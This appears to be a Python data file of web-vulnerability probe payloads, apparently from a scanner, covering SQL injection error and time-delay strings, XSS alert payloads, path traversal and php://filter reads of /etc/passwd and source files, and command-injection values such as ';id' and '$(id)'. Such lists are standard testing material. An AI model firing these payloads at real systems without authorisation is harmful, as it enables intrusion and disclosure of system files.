SQLI_ERROR = ["'", "\"", "')", "';", "1'", "1\"", "'--", "')--", "';--"]
SQLI_TIME = [
    "' AND SLEEP(3)-- -",
    "' AND pg_sleep(3)-- -",
    "'; WAITFOR DELAY '0:0:3'--",
    "' OR SLEEP(3)-- -",
]
XSS_PAYLOADS = [
    "<script>alert(1)</script>",
    "<img src=x onerror=alert(1)>",
    "\"><svg onload=alert(1)>",
    "'><script>alert(1)</script>",
]
LFI_PAYLOADS = [
    "../../../../etc/passwd",
    "..%2F..%2F..%2F..%2Fetc%2Fpasswd",
    "/etc/passwd",
    "php://filter/convert.base64-encode/resource=index",
]
CMDI_PAYLOADS = [";id", "|id", "$(id)", "`id`", "; whoami"]
